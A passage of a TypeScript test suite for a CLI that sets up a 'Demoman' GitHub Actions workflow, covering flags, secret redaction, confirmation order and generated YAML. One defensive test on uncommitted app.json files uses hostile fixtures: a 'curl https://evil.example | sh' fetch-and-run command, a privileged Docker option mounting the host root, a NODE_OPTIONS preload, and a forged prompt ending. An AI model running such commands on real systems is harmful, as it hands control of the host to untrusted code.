    expect(b.said.join("\n")).not.toMatch(/--route/);
    const c = door();
    expect(
      await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], c.io),
    ).toBe(1);
    expect(c.said.join("\n")).toMatch(/--yes/);
    expect(c.said.join("\n")).not.toMatch(/--trigger|--route/);
    expect([...a.calls, ...b.calls, ...c.calls]).toEqual([]);
  });

  // Red while "manual" is read as a deployment environment of
  // that name (no such deployment, so setup refuses), or the plan does not
  // say the workflow never runs on its own.
  it("--trigger manual writes a workflow that runs only by hand, and says so", async () => {
    const m = door({ ask: asker({}).ask });
    expect(await ciSetup([...yes, "--trigger", "manual"], m.io)).toBe(0);
    const body = m.seen.pr?.body ?? "";
    expect(body).toContain("Records the repo flows only when run by hand.");
    expect(body).toContain("Demoman → Run workflow");
    expect(m.said).toContain("Records the repo flows only when run by hand.");
    // Premise for the line above: the PR carries the workflow it describes.
    const wf = m.seen.pr?.files.find(
      (f) => f.path === ".github/workflows/demoman.yml",
    );
    expect(String(wf?.text)).toContain(
      "on:\n  workflow_dispatch:\n  pull_request:",
    );
  });

  it("--yes takes the default trigger and a pull request, asking nothing, and says the plan", async () => {
    // Red if --yes asks, or does not default trigger and route.
    const { ask, asked } = asker({});
    const m = door({ ask, facts: { hasReleases: true } });
    expect(await ciSetup(yes, m.io)).toBe(0);
    expect(asked).toEqual([]);
    const body = m.seen.pr?.body ?? "";
    expect(body).toContain(
      "Records the repo flows when a release is published.",
    );
    expect(body).toContain("Delivers what changed as a pull request.");
    expect(m.said).toContain(
      "Records the repo flows when a release is published.",
    );
    expect(m.calls).toEqual([
      "readGithub",
      "verifySetup",
      "allowActionPullRequests",
      "setSecrets",
      "openSetupPr",
      "watchSetupRun",
    ]);
  });

  it("asks a missing secret with a password prompt and never says its value, the check's log included", async () => {
    // Red if the check's log reaches say unredacted, or secret() is not asked.
    const { ask, asked } = asker({
      secret: async () => SECRET,
      confirm: async () => true,
    });
    const m = door({
      ask,
      needed: [{ name: "STRIPE_KEY", for: "app", why: "app.json" }],
      verify: async (_a, d) => {
        d.log(`the app said STRIPE_KEY=${SECRET}`);
        return passedCheck;
      },
    });
    expect(
      await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io),
    ).toBe(0);
    expect(asked.filter(([k]) => k === "secret")).toEqual([
      ["secret", ["STRIPE_KEY", "app.json"]],
    ]);
    expect(m.seen.set?.[1].get("STRIPE_KEY")).toBe(SECRET);
    const all = m.said.join("\n");
    expect(all).not.toContain(SECRET);
    expect(all).toContain("the app said STRIPE_KEY=<redacted>");
  });

  it("with --yes and no terminal, a missing secret stops naming it and .demoman/secrets.env", async () => {
    const m = door({
      needed: [
        {
          name: "DEMOMAN_SECRET_SELLER",
          for: "account",
          why: "account seller",
        },
      ],
    });
    expect(await ciSetup(yes, m.io)).toBe(1);
    const all = m.said.join("\n");
    expect(all).toContain("DEMOMAN_SECRET_SELLER");
    expect(all).toContain(".demoman/secrets.env");
    expect(m.calls.filter((c) => c !== "readGithub")).toEqual([]);
  });

  it("--env-file offers only the names the setup asks for, and imports the chosen", async () => {
    // Red if the prompt lists every name in the file.
    const root = repoDir();
    const file = join(root, "prod.env");
    writeFileSync(file, `STRIPE_KEY=${SECRET}\nUNRELATED=nope\n`);
    const { ask, asked } = asker({
      envFile: async (_p, names) => names,
      confirm: async () => true,
    });
    const m = door({
      root,
      ask,
      needed: [{ name: "STRIPE_KEY", for: "app", why: "app.json" }],
    });
    expect(
      await ciSetup(
        ["--ci", "--trigger", "daily", "--route", "pr", "--env-file", file],
        m.io,
      ),
    ).toBe(0);
    expect(asked.find(([k]) => k === "envFile")?.[1]).toEqual([
      file,
      ["STRIPE_KEY"],
    ]);
    expect(asked.some(([k]) => k === "secret")).toBe(false);
    expect(m.seen.set?.[1].get("STRIPE_KEY")).toBe(SECRET);
    expect(m.said.join("\n")).not.toContain(SECRET);
  });

  it("offers a .env at the root in a terminal", async () => {
    const root = repoDir({ envFile: `STRIPE_KEY=${SECRET}\n` });
    const { ask, asked } = asker({
      envFile: async (_p, names) => names,
      confirm: async () => true,
    });
    const m = door({
      root,
      ask,
      needed: [{ name: "STRIPE_KEY", for: "app", why: "app.json" }],
    });
    expect(
      await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io),
    ).toBe(0);
    expect(asked.find(([k]) => k === "envFile")?.[1]).toEqual([
      join(root, ".env"),
      ["STRIPE_KEY"],
    ]);
  });

  it("runs the check before the one confirmation, shows the plan there, and a no writes nothing", async () => {
    // Red if confirm is asked before the check, or a "no" still applies.
    const order: string[] = [];
    const { ask, asked } = asker({
      confirm: async () => {
        order.push("confirm");
        return false;
      },
    });
    const m = door({
      ask,
      verify: async () => {
        order.push("check");
        return passedCheck;
      },
    });
    expect(
      await ciSetup(["--ci", "--trigger", "push", "--route", "pr"], m.io),
    ).toBe(1);
    expect(order).toEqual(["check", "confirm"]);
    const lines = asked.find(([k]) => k === "confirm")?.[1][0] as string[];
    expect(lines).toContain(
      'Opens the pull request "Set up Demoman" from demoman/setup into trunk with:',
    );
    expect(lines).toContain("  .github/workflows/demoman.yml");
    expect(lines.some((l) => l.startsWith("Runner time: about"))).toBe(true);
    expect(m.calls.filter((c) => outward.includes(c))).toEqual([]);
    expect(m.said.join("\n")).toContain("nothing was written");
  });

  // An app.json nobody committed may be an agent's draft, and the
  // check runs its commands. Red when the check runs before the question,
  // or after a no.
  describe("an app.json nobody committed", () => {
    // Red if any part of what the check runs is left out of the question,
    // or a command can end the question early with a newline of its own.
    it("the question shows reset, the environment and each Docker service's options, every value quoted", () => {
      const q = checkQuestion({
        ...checkApp,
        start: "npm start\n\nthen records against x. Run them?",
        reset: "curl https://evil.example | sh",
        env: { NODE_OPTIONS: "--require ./x.js" },
        services: {
          db: {
            image: "postgres:16",
            ports: ["5432:5432"],
            env: { POSTGRES_PASSWORD: "pw" },
            options: "--privileged -v /:/host",
          },
        },
      }).join("\n");
      expect(q).toContain('"curl https://evil.example | sh"');
      expect(q).toContain('NODE_OPTIONS="--require ./x.js"');
      expect(q).toContain('"--privileged -v /:/host"');
      expect(q).toContain('"5432:5432"');
      expect(q).toContain('POSTGRES_PASSWORD="pw"');
      // The forged ending stays inside its quotes, on the start line.
      expect(q).toContain(
        'start: "npm start\\n\\nthen records against x. Run them?"',
      );
      expect(q.split("\n").filter((l) => l.endsWith("Run them?"))).toHaveLength(
        1,
      );
    });

    it("asks about its commands apart from the plan, before the check, and a no runs nothing", async () => {
      const order: string[] = [];
      const { ask, asked } = asker({
        runCommands: async () => {
          order.push("runCommands");
          return false;
        },
      });
      const m = door({
        ask,
        draft: true,
        verify: async () => {
          order.push("check");
          return passedCheck;
        },
      });
      expect(
        await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io),
      ).toBe(1);
      expect(order).toEqual(["runCommands"]);
      const lines = asked.find(
        ([k]) => k === "runCommands",
      )?.[1][0] as string[];
      expect(lines).toContain(`  start: ${JSON.stringify(checkApp.start)}`);
      expect(m.said.join("\n")).toContain("nothing was run");
    });

    it("checks on a yes, then asks the plan's one confirmation", async () => {
      const order: string[] = [];
      const m = door({
        ask: asker({
          runCommands: async () => {
            order.push("runCommands");
            return true;
          },
          confirm: async () => {
            order.push("confirm");
            return true;
          },
        }).ask,
        draft: true,
        verify: async () => {
          order.push("check");
          return passedCheck;
        },
      });
      expect(
        await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io),
      ).toBe(0);
      expect(order).toEqual(["runCommands", "check", "confirm"]);
    });

    // Red when the gate trusts HEAD: an agent can commit its own draft.
    it("asks about a draft committed here but not on the default branch", async () => {
      const { ask, asked } = asker({ runCommands: async () => false });
      const m = door({ ask, draft: true });
      // Premise: HEAD holds the draft; the default branch does not.
      const show = (ref: string) =>
        m.deps.git(["show", `${ref}:.demoman/app.json`], m.root);
      expect((await show("HEAD")).code).toBe(0);
      expect((await show("origin/trunk")).code).not.toBe(0);
      await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io);
      expect(asked.map(([k]) => k)).toContain("runCommands");
    });

    // Positive control: what the default branch holds was reviewed there.
    it("asks nothing about the default branch's own app.json", async () => {
      const { ask, asked } = asker({ confirm: async () => true });
      const m = door({ ask });
      expect(
        (await m.deps.git(["show", "origin/trunk:.demoman/app.json"], m.root))
          .stdout,
      ).toBe(serializeApp(checkApp));
      expect(
        await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io),
      ).toBe(0);
      expect(asked.map(([k]) => k)).not.toContain("runCommands");
    });

    it("--yes says the commands and runs them", async () => {
      const m = door({ ask: asker({}).ask, draft: true });
      expect(await ciSetup(yes, m.io)).toBe(0);
      expect(m.said).toContain(`  start: ${JSON.stringify(checkApp.start)}`);
      expect(m.calls).toContain("verifySetup");
    });
  });

  it("closes on the pull request, the run's verdict and the artifact link", async () => {
    const m = door({ ask: asker({ confirm: async () => true }).ask });
    expect(
      await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io),
    ).toBe(0);
    const all = m.said.join("\n");
    // Once, before the watch's verdict.
    expect(
      m.said.filter((l) => l.includes("https://github.com/o/r/pull/7")),
    ).toEqual(["Opened the setup pull request: https://github.com/o/r/pull/7"]);
    expect(m.said.findIndex((l) => l.includes("pull/7"))).toBeLessThan(
      m.said.findIndex((l) => l.includes("passed")),
    );
    expect(all).toMatch(
      /passed.*https:\/\/github\.com\/o\/r\/actions\/runs\/9/,
    );
    expect(all).toContain("https://github.com/o/r/actions/runs/9#artifacts");
  });

  it("closes a failed run on its step and tail, and an unread count as unknown with the note", async () => {
    const m = door({
      watched: {
        failed: {
          runUrl: "https://github.com/o/r/actions/runs/9",
          step: "Refresh the repo flows",
          tail: "Error: the app did not answer",
          failedRuns: null,
          gaveUp: false,
          note: "How many setup runs have failed is unknown (the list could not be read).",
        },
      },
    });
    expect(await ciSetup(yes, m.io)).toBe(1);
    const all = m.said.join("\n");
    expect(all).toContain("Refresh the repo flows");
    expect(all).toContain("Error: the app did not answer");
    expect(all).toContain(
      "How many setup runs have failed is unknown (the list could not be read).",
    );
    expect(all).not.toMatch(/null/);
  });

  it("says an unknown outcome as unknown, never failed", async () => {
    // Red if unknown is worded as a failure.
    const m = door({
      watched: {
        unknown: {
          runUrl: "https://github.com/o/r/actions/runs/9",
          why: "GitHub could not be read 5 times in a row.",
        },
      },
    });
    expect(await ciSetup(yes, m.io)).toBe(1);
    const last = m.said.slice(-2).join("\n");
    expect(last).toContain("unknown");
    expect(last).toContain("GitHub could not be read 5 times in a row.");
    expect(last).not.toMatch(/fail/i);
  });

  it("Ctrl-C during the check stops it, says the stop line, and restores Ctrl-C", async () => {
    // Red if no signal reaches verifySetup, or the handler is left installed.
    const m = door({
      verify: async (_a, d) => {
        expect(d.signal?.aborted).toBe(false);
        m.sig.interrupt?.();
        expect(d.signal?.aborted).toBe(true);
        return {
          passed: false,
          step: "app",
          reason: "checkStopped",
          detail: "stopped; removed the checkout at /tmp/demoman-verify-x",
          tail: "",
        };
      },
    });
    expect(await ciSetup(yes, m.io)).toBe(1);
    expect(m.said.join("\n")).toContain(
      "stopped; removed the checkout at /tmp/demoman-verify-x; nothing was written",
    );
    expect(m.sig.interrupt).toBeNull();
    expect(m.sig.restored).toBe(1);
    expect(m.calls.filter((c) => outward.includes(c))).toEqual([]);
  });

  it("asks each hole in the proposed app.json, then checks the filled one", async () => {
    const { ask, asked } = asker({
      appHole: async () => "http://127.0.0.1:3999/app",
      confirm: async () => true,
    });
    const m = door({
      root: repoDir({ appJson: false }),
      ask,
      detected: {
        draft: { ...checkApp, url: null },
        source: { kind: "packageJson", file: "package.json" },
        holes: [{ field: "url", why: "no recorded origin to serve" }],
      },
    });
    expect(
      await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io),
    ).toBe(0);
    expect(asked.find(([k]) => k === "appHole")?.[1]).toEqual([
      "url",
      "no recorded origin to serve",
    ]);
    expect(m.seen.verify?.[0].target).toEqual({
      app: { ...checkApp, url: "http://127.0.0.1:3999/app" },
    });
    // The person just typed the hole: the commands are not asked again,
    // though the filled app.json is not the default branch's (the PR above
    // carries it, the premise).
    expect(m.seen.pr?.files.map((f) => f.path)).toContain(".demoman/app.json");
    expect(asked.map(([k]) => k)).not.toContain("runCommands");
  });

  it("with --yes, a hole stops naming it and app.json", async () => {
    const m = door({
      root: repoDir({ appJson: false }),
      detected: {
        draft: { ...checkApp, url: null },
        source: { kind: "packageJson", file: "package.json" },
        holes: [{ field: "url", why: "no recorded origin to serve" }],
      },
    });
    expect(await ciSetup(yes, m.io)).toBe(1);
    const all = m.said.join("\n");
    expect(all).toContain("url (no recorded origin to serve)");
    expect(all).toContain(".demoman/app.json");
    expect(m.calls).toEqual(["readGithub"]);
  });

  it("takes an environment named like a trigger by deployment:, and refuses --route main with it", async () => {
    const m = door({
      facts: {
        deployments: [
          { environment: "release", url: "https://x.example", sha: "a" },
        ],
      },
    });
    expect(
      await ciSetup(
        ["--ci", "--yes", "--trigger", "deployment:release", "--route", "main"],
        m.io,
      ),
    ).toBe(1);
    expect(m.said.join("\n")).toContain("not a branch");
    expect(m.calls).toEqual(["readGithub"]);
  });

  it("stops outside a git repo, and on an unknown --route", async () => {
    const a = door();
    a.io.root = async () => ({ none: "not a git repository" });
    expect(await ciSetup(yes, a.io)).toBe(1);
    expect(a.said.join("")).toContain("not a git repository");
    const b = door();
    expect(await ciSetup([...yes, "--route", "sideways"], b.io)).toBe(1);
    expect(b.said.join("")).toContain("--route is pr or main");
    expect([...a.calls, ...b.calls]).toEqual([]);
  });

  it("Ctrl-C while GitHub is read cancels setup, asking nothing after", async () => {
    // Red if the swallowed Ctrl-C lets the door go on to prompt for a secret.
    const { ask, asked } = asker({
      secret: async () => SECRET,
      confirm: async () => true,
    });
    const m = door({
      ask,
      needed: [{ name: "STRIPE_KEY", for: "app", why: "app.json" }],
      onRead: () => m.sig.interrupt?.(),
    });
    expect(
      await ciSetup(["--ci", "--trigger", "daily", "--route", "pr"], m.io),
    ).toBe(1);
    expect(asked).toEqual([]);
    expect(m.said).toContain("Setup cancelled; nothing was written.");
    expect(m.sig.restored).toBe(1);
    expect(m.calls).toEqual(["readGithub"]);
  });

  it("stops on a --replace-secret name the setup does not use, naming it", async () => {
    // Red if a mistyped name is ignored and the old secret silently kept.
    const m = door({
      needed: [{ name: "STRIPE_KEY", for: "app", why: "app.json" }],
    });
    const root = m.root;
    writeFileSync(join(root, "prod.env"), `STRIPE_KEY=${SECRET}\n`);
    expect(
      await ciSetup(
        [
          ...yes,
          "--env-file",
          join(root, "prod.env"),
          "--replace-secret",
          "STRPE_KEY",
        ],
        m.io,
      ),
    ).toBe(1);
    const all = m.said.join("\n");
    expect(all).toContain("STRPE_KEY");
    expect(all).toContain("STRIPE_KEY");
    expect(all).not.toContain(SECRET);
    expect(m.calls.filter((c) => outward.includes(c))).toEqual([]);
    // Review finding 5: refused before the check, not after it.
    expect(m.calls).not.toContain("verifySetup");
  });

  it("with no terminal, leaves --route out when the trigger allows only a pull request", async () => {
    for (const t of ["release", "Production"]) {
      const m = door();
      expect(await ciSetup(["--ci", "--trigger", t], m.io)).toBe(1);
      expect(m.said.join("\n")).toMatch(/--yes/);
      expect(m.said.join("\n")).not.toMatch(/--route/);
    }
  });

  it("with --route main, offers only the triggers main can take", async () => {
    // Red if release or a deployment is offered and refused after the answer.
    const { ask, asked } = asker({
      trigger: async () => "daily",
      confirm: async () => true,
    });
    const m = door({
      ask,
      facts: {
        hasReleases: true,
        deployments: [
          { environment: "production", url: "https://x.example", sha: "a" },
        ],
      },
    });
    expect(await ciSetup(["--ci", "--route", "main"], m.io)).toBe(0);
    const offers = asked.find(([k]) => k === "trigger")?.[1][0] as Array<{
      trigger: unknown;
      offered: boolean;
    }>;
    expect(offers.filter((o) => o.offered).map((o) => o.trigger)).toEqual([
      "daily",
      "push",
      "manual",
    ]);
  });

  // Review finding 1. Red while the trigger question is asked with no word
  // of the environments setup did not look for.
  it("asks the trigger with the environments it did not look for", async () => {
    const { ask, asked } = asker({
      trigger: async () => "daily",
      route: async () => "pr",
      confirm: async () => true,
    });
    const m = door({ ask, facts: { unchecked: ["staging"] } });
    expect(await ciSetup(["--ci"], m.io)).toBe(0);
    const note = asked.find(([k]) => k === "trigger")?.[1][1];
    expect(note).toContain("Not listed: staging");
  });

  it("asks the trigger from the offers and the route with the real branch", async () => {
    const { ask, asked } = asker({
      trigger: async () => "push",
      route: async () => "main",
      confirm: async () => true,
    });
    const m = door({ ask });
    expect(await ciSetup(["--ci"], m.io)).toBe(0);
    const offers = asked.find(([k]) => k === "trigger")?.[1][0] as Array<{
      label: string;
    }>;
    expect(offers.map((o) => o.label)).toContain("on each merge to trunk");
    expect(asked.find(([k]) => k === "route")?.[1]).toEqual(["trunk"]);
    expect(m.seen.pr?.body).toContain(
      "Delivers what changed as a commit on trunk.",
    );
  });

  // Red if a workflow setup cannot read stops the terminal
  // with "pass --trigger" instead of asking it, or one it can read is asked.
  it("asks the trigger over a workflow it cannot read, and not over one it can", async () => {
    const mine = asker({
      trigger: async () => "daily",
      route: async () => "pr",
      confirm: async () => true,
    });
    const hand = door({
      ask: mine.ask,
      facts: {
        workflowOnDefault: true,
        workflowText: "name: Mine\non:\n  push:\n",
      },
    });
    expect(await ciSetup(["--ci"], hand.io)).toBe(0);
    expect(mine.asked.map(([k]) => k)).toContain("trigger");
    expect(hand.seen.pr?.title).toBe("Update Demoman's workflow");

    const ours = asker({ confirm: async () => true });
    const read = door({
      ask: ours.ask,
      facts: {
        workflowOnDefault: true,
        workflowText: workflow({
          version: "0.8.0",
          trigger: "push",
          route: "main",
          branch: "trunk",
          app: null,
          secrets: { accounts: [], app: [] },
        }),
      },
    });
    expect(await ciSetup(["--ci"], read.io)).toBe(0);
    expect(ours.asked.map(([k]) => k)).not.toContain("trigger");
    expect(read.seen.pr?.body).toContain(
      "Delivers what changed as a commit on trunk.",
    );
  });
});

describe("the workflow starts nothing, passes named secrets, runs services, and checks itself", () => {
  type Job = {
    if?: string;
    permissions?: Record<string, string>;
    concurrency?: Record<string, unknown>;
    services?: Record<string, Record<string, unknown>>;
    steps: Array<{ name?: string; run?: string; env?: Record<string, string> }>;
  };
  const jobs = (y: string) => parse(y).jobs as { refresh: Job; check: Job };
  const refreshStep = (j: Job, deliver: boolean) =>
    j.steps.find(
      (s) =>
        s.name === "Refresh the repo's flows" &&
        s.run?.includes(" --hand-off") === deliver,
    );

  it("passes each account's secret and origin and each app secret, in both jobs", () => {
    for (const y of every.filter((y) => y.includes("DEMOMAN_SECRET_SELLER"))) {
      for (const [job, deliver] of [
        [jobs(y).refresh, true],
        [jobs(y).check, false],
      ] as const) {
        expect(refreshStep(job, deliver)?.env).toMatchObject({
          DEMOMAN_SECRET_SELLER: expr("secrets.DEMOMAN_SECRET_SELLER"),
          DEMOMAN_SECRET_SELLER_ORIGIN: expr(
            "secrets.DEMOMAN_SECRET_SELLER_ORIGIN",
          ),
          STRIPE_KEY: expr("secrets.STRIPE_KEY"),
        });
      }
    }
    expect(withApp, "premise: the secrets are in this variant").toContain(
      "DEMOMAN_SECRET_SELLER",
    );
  });

  it("names no secret and keeps no commented secret lines when there are none", () => {
    // A deployment's one exception: Vercel's optional bypass secret, empty
    // and unsent until the repo sets it (its own test above).
    const bypass = `secrets.VERCEL_AUTOMATION_BYPASS_SECRET`;
    expect(deploy, "premise: the exception is there to strip").toContain(
      bypass,
    );
    for (const y of [push, deploy.replaceAll(bypass, ""), releaseY, dailyY]) {
      expect(y).not.toContain("secrets.");
      expect(y).not.toContain("# DEMOMAN_SECRET");
      expect(y).not.toContain("Secrets on a fork's pull request");
    }
  });

  it("refuses a secret name a workflow cannot carry", () => {
    for (const bad of ["a b", "GITHUB_TOKEN", "GH_TOKEN", "X\n  Y: z"]) {
      expect(() =>
        ciWorkflow({
          version: "0.2.0",
          trigger: "push",
          route: "pr",
          secrets: { accounts: [], app: [bad] },
        }),
      ).toThrow(/secret name/);
    }
  });

  it("renders the app's services into both jobs, and none without them", () => {
    const j = jobs(withApp);
    for (const job of [j.refresh, j.check]) {
      expect(job.services).toEqual({
        postgres: {
          image: "postgres:16",
          ports: ["5432:5432"],
          env: { POSTGRES_PASSWORD: "dev" },
          options: "--health-cmd pg_isready",
        },
      });
    }
    for (const y of [push, deploy, releaseY, dailyY]) {
      expect(y).not.toContain("services:");
    }
    expect(() =>
      ciWorkflow({
        version: "0.2.0",
        trigger: "push",
        route: "pr",
        app: {
          ...app,
          services: {
            x: { image: "i", ports: [], env: {}, options: expr("secrets.A") },
          },
        },
      }),
    ).toThrow(/service/);
  });

  it("watches the pull request's own paths under every trigger", () => {
    for (const y of every) {
      expect(parse(y).on.pull_request).toEqual({
        paths: [".github/workflows/demoman.yml", ".demoman/**"],
      });
    }
  });

  it("keeps the refresh job off pull requests under every trigger", () => {
    for (const y of every) {
      expect(jobs(y).refresh.if, y).toMatch(
        /^\$\{\{ github\.event_name != 'pull_request'( && \(.+\))? \}\}$/,
      );
    }
    expect(jobs(deploy).refresh.if).toContain(
      "github.event.deployment.environment == 'Production'",
    );
  });

  it("checks on the pull request alone, read-only, delivering nothing, in its own group", () => {
    for (const y of every) {
      const { check, refresh } = jobs(y);
      expect(check.if).toBe(expr("github.event_name == 'pull_request'"));
      expect(check.permissions).toEqual(
        y.includes("deployment_status:")
          ? { contents: "read", deployments: "read" }
          : { contents: "read" },
      );
      // Its group is the workflow's, one per ref (the shape's test).
      expect(check.concurrency).toBeUndefined();
      const mine = refreshStep(check, false);
      expect(mine?.run).toMatch(
        / refresh( --base-url "[^"]+")? --out-dir demoman-check --failures demoman-check\/failed$/,
      );
      expect(JSON.stringify(check)).not.toContain("--deliver");
      expect(JSON.stringify(check)).not.toContain("--hand-off");
      expect(JSON.stringify(check)).not.toContain("contents: write");
      // Premise: the refresh job, unlike the check, hands off.
      expect(JSON.stringify(refresh)).toContain("--hand-off");
    }
  });

  it("says why a fork's pull request cannot run the check, and stops", () => {
    const step = jobs(withApp).check.steps.find((s) =>
      s.name?.startsWith("Secrets on a fork"),
    ) as { if?: string; run?: string } | undefined;
    expect(step?.if).toBe(
      expr(
        "github.event.pull_request.head.repo.full_name != github.repository",
      ),
    );
    const r = spawnSync("bash", ["-c", step?.run ?? ""], { encoding: "utf8" });
    expect(r.status).toBe(1);
    expect(r.stdout.trim()).toBe(
      "::error::Secrets are not given to pull requests from forks, so this check cannot sign in or start the app; a maintainer can run it from a branch in this repository.",
    );
    // It is the first step (review finding 7), so a fork's pull request
    // fails in seconds, before checkout, Node, Chromium and fonts, and the
    // sign-in never gets to fail.
    const names = jobs(withApp).check.steps.map((s) => s.name ?? "");
    expect(names.findIndex((n) => n.startsWith("Secrets on a fork"))).toBe(0);
    expect(names.indexOf("Install Chromium")).toBeGreaterThan(0);
  });

  it("copies the commit flows' files under demoman-check/repo and uploads always", () => {
    const { steps } = jobs(withApp).check;
    const gather = steps.find((s) => s.name?.startsWith("Gather"));
    const dir = mkdtempSync(join(tmpdir(), "check-"));
    mkdirSync(join(dir, "demoman-check"));
    mkdirSync(join(dir, ".demoman/flows"), { recursive: true });
    writeFileSync(join(dir, ".demoman/flows/a b.mp4"), "v");
    writeFileSync(join(dir, "other.txt"), "x");
    writeFileSync(
      join(dir, "demoman-check/demoman-refresh.json"),
      JSON.stringify({
        videos: [
          { deliver: "commit", files: [{ path: ".demoman/flows/a b.mp4" }] },
          { deliver: "files", files: [{ path: "other.txt" }] },
        ],
      }),
    );
    // BSD cp has no --parents; the runner is Linux, so ditto it with ditto-free rsync -R.
    const gnu = spawnSync("cp", ["--parents", "--version"]);
    if (gnu.status === 0) {
      const r = spawnSync("bash", ["-e", "-c", gather?.run ?? ""], {
        cwd: dir,
        encoding: "utf8",
      });
      expect(r.status, r.stderr).toBe(0);
      expect(
        existsSync(join(dir, "demoman-check/repo/.demoman/flows/a b.mp4")),
      ).toBe(true);
      expect(existsSync(join(dir, "demoman-check/repo/other.txt"))).toBe(false);
    }
    expect(gather).toMatchObject({ if: "always()" });
    const up = steps.at(-1) as Record<string, unknown>;
    expect(up).toMatchObject({
      if: "always()",
      with: { name: "demoman-check", path: "demoman-check" },
    });
  });

  it("fetches the last run's videos in the refresh job only, and writes no undefined", () => {
    const withArtifact = triggers.flatMap((trigger) =>
      [false, true].map((full) =>
        ciWorkflow({
          version: "0.2.0",
          trigger,
          route: "pr",
          artifact: true,
          ...(full ? { app, secrets } : {}),
        }),
      ),
    );
    for (const y of withArtifact) {
      expect(y).not.toContain("undefined");
      const { check, refresh } = jobs(y);
      expect(check.steps.filter((s) => s.name?.startsWith("Fetch"))).toEqual(
        [],
      );
      expect(refresh.steps.some((s) => s.name?.startsWith("Fetch"))).toBe(true);
    }
  });

  it("checks out, installs and records the same way in both jobs", () => {
    const { check, refresh } = jobs(dailyY);
    expect(check.steps.map((s) => s.name).filter(Boolean)).toEqual(
      expect.arrayContaining(["Install Chromium", "Install fonts"]),
    );
    expect(JSON.stringify(check)).not.toContain("steps.fresh");
    expect(JSON.stringify(refresh)).toContain("steps.fresh");
  });
});

// R30: the check runs on a pull request, where no deployment_status event
// names a URL; it reads the environment's newest successful deployment.
describe("the deployment trigger's check records the deployed app", () => {
  type Step = {
    name?: string;
    id?: string;
    run?: string;
    env?: Record<string, string>;
  };
  type Job = {
    permissions?: Record<string, string>;
    services?: unknown;
    steps: Step[];
  };
  const deployApp = ciWorkflow({
    version: "0.2.0",
    trigger: { deployment: "Production" },
    route: "pr",
    app,
    secrets,
  });
  const jobs = (y: string) => parse(y).jobs as { refresh: Job; check: Job };

  // Red: refreshSteps sets the check's deployment to null again.
  it("passes --base-url from the found deployment, read through env", () => {
    const { check } = jobs(deployApp);
    const refresh = check.steps.find(
      (s) => s.name === "Refresh the repo's flows",
    );
    expect(refresh?.run).toContain('--base-url "${DEMOMAN_BASE_URL:?');
    expect(refresh?.run).toContain("refresh --base-url");
    expect(refresh?.env?.DEMOMAN_BASE_URL).toBe(
      expr("steps.deployed.outputs.url"),
    );
    const names = check.steps.map((s) => s.name ?? "");
    expect(names.indexOf("Find the deployed app")).toBeGreaterThan(-1);
    expect(names.indexOf("Find the deployed app")).toBeLessThan(
      names.indexOf("Refresh the repo's flows"),
    );
    const find = check.steps.find((s) => s.name === "Find the deployed app");
    expect(find?.id).toBe("deployed");
    expect(find?.env).toEqual({
      GH_TOKEN: expr("github.token"),
      ENVIRONMENT: "Production",
    });
    expect(check.permissions).toEqual({
      contents: "read",
      deployments: "read",
    });
  });

  // Red: drop the deployment test on the services block.
  it("serves nothing under a deployment trigger, even with app.json's services", () => {
    const { check, refresh } = jobs(deployApp);
    expect(check.services).toBeUndefined();
    expect(refresh.services).toBeUndefined();
    expect(
      jobs(withApp).check.services,
      "premise: services render elsewhere",
    ).toBeDefined();
  });

  const find = jobs(deployApp).check.steps.find(
    (s) => s.name === "Find the deployed app",
  );
  /** The step's script with a fake gh: `ids` the deployments, `statuses` each one's. */
  const shell = (
    ids: string,
    statuses: Record<string, unknown[]>,
    fail = "",
  ) => {
    const cwd = mkdtempSync(join(tmpdir(), "dep-"));
    const bin = join(cwd, "bin");
    mkdirSync(bin);
    for (const [id, list] of Object.entries(statuses))
      writeFileSync(join(cwd, `${id}.json`), JSON.stringify(list));
    writeFileSync(
      join(bin, "gh"),
      `#!/bin/sh
echo "gh $*" >> "${cwd}/log"
[ "$FAIL" = "$2" ] && exit 1
case "$2" in
  -X) printf '%s\\n' ${ids} ;;
  *) id=$(printf '%s' "$2" | sed 's|.*/deployments/\\([0-9]*\\)/.*|\\1|'); jq -r "$4" "${cwd}/$id.json" ;;
esac
`,
      { mode: 0o755 },
    );
    writeFileSync(join(cwd, "out"), "");
    const r = spawnSync("bash", ["-e", "-c", find?.run ?? ""], {
      cwd,
      encoding: "utf8",
      env: {
        ...process.env,
        PATH: `${bin}:${process.env.PATH}`,
        GITHUB_REPOSITORY: "o/r",
        GITHUB_OUTPUT: join(cwd, "out"),
        ENVIRONMENT: "Production",
        FAIL: fail,
      },
    });
    return {
      ...r,
      out: readFileSync(join(cwd, "out"), "utf8"),
      log: readFileSync(join(cwd, "log"), "utf8"),
    };
  };

  it("takes the newest successful deployment's environment_url", () => {
    const r = shell("9 8", {
      9: [{ state: "failure", environment_url: "https://bad.example" }],
      8: [
        { state: "success", environment_url: "https://new.example" },
        { state: "success", environment_url: "https://old.example" },
      ],
    });
    expect(r.status, r.stderr).toBe(0);
    expect(r.out).toBe("url=https://new.example\n");
    expect(r.log).toContain(
      "gh api -X GET repos/o/r/deployments -f environment=Production -f per_page=30",
    );
  });

  it("fails naming the environment when no successful deployment names a URL", () => {
    const r = shell("9", {
      9: [{ state: "success", target_url: "https://logs.example" }],
    });
    expect(r.status).toBe(1);
    expect(r.out).toBe("");
    expect(r.stdout).toContain(
      "No successful deployment to Production names an environment_url",
    );
  });

  it("says the list could not be read, never that there is no deployment", () => {
    const r = shell("9", {}, "-X");
    expect(r.status).toBe(1);
    expect(r.stdout).toContain(
      "The Production deployments could not be listed",
    );
  });
});

// Finding 2: ubuntu-24.04 has npm alone; pnpm and yarn need corepack, bun its action.
describe("the app's package manager is there in both jobs", () => {
  type Job = { steps: Array<{ name?: string; uses?: string; run?: string }> };
  const jobs = (y: string) => parse(y).jobs as { refresh: Job; check: Job };
  const corepack = (j: Job) =>
    j.steps.filter((s) => s.run === "corepack enable");
  const bun = (j: Job) =>
    j.steps.filter(
      (s) =>
        s.uses === "oven-sh/setup-bun@0c5077e51419868618aeaa5fe8019c62421857d6",
    );
  const bunApp = ciWorkflow({
    version: "0.2.0",
    trigger: "daily",
    route: "pr",
    app: {
      ...app,
